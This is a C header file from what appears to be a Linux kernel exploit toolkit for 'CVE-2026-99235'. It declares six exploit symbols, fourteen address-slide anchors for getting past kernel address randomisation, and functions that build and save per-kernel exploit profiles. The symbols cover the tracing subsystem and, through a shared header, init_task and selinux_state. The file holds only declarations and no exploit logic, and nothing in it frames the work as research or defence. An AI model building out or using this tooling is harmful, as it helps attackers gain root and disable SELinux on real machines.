/* CVE-2026-99235 scheme profile layer.
 * It consumes the shared kernel binding (src/engine/binding.c) and owns the
 * 99235 format=2 fields: six exploit symbols, 14 slide anchors, validation,
 * profile persistence and the mkprofile/profile commands. */
#ifndef P99235_PROFILE_H
#define P99235_PROFILE_H

#include "../engine/engine.h"

#define ANCH_N 14

extern int g_anch_n, g_anch_ok;
extern unsigned long g_anch_link[16], g_anch_size[16];

/* 99235-specific link symbols (shared init_task/selinux_state live in engine.h). */
#define S_TRACE_EVENT_REG   kb_sym_rt("trace_event_reg")
#define S_TE_REG_JT         kb_sym_rt("trace_event_reg.cfi_jt")
#define S_GLOBAL_TRACE      kb_sym_rt("global_trace")
#define S_NAMED_TRIGGERS    kb_sym_rt("named_triggers")
#define S_TRIGGER_HIST_CMD  kb_sym_rt("trigger_hist_cmd")
#define S_OK_TO_FREE        kb_sym_rt("ok_to_free_tracepoints")

struct p99235_binding {
    const char *release;
    const char *text;
};
const struct p99235_binding *p99235_builtin_for(const char *text);

int p99235_profile_defaults(void);
int p99235_load_profile(void);
int p99235_profile_gate(int for_mkprofile);
int p99235_save_profile(void);
int p99235_build_profile(unsigned long slide);
int p99235_syms_from_kallsyms(void);
int p99235_preflight(void);
int p99235_profile_create(void);
int p99235_mkprofile(int argc, char **argv);

#endif
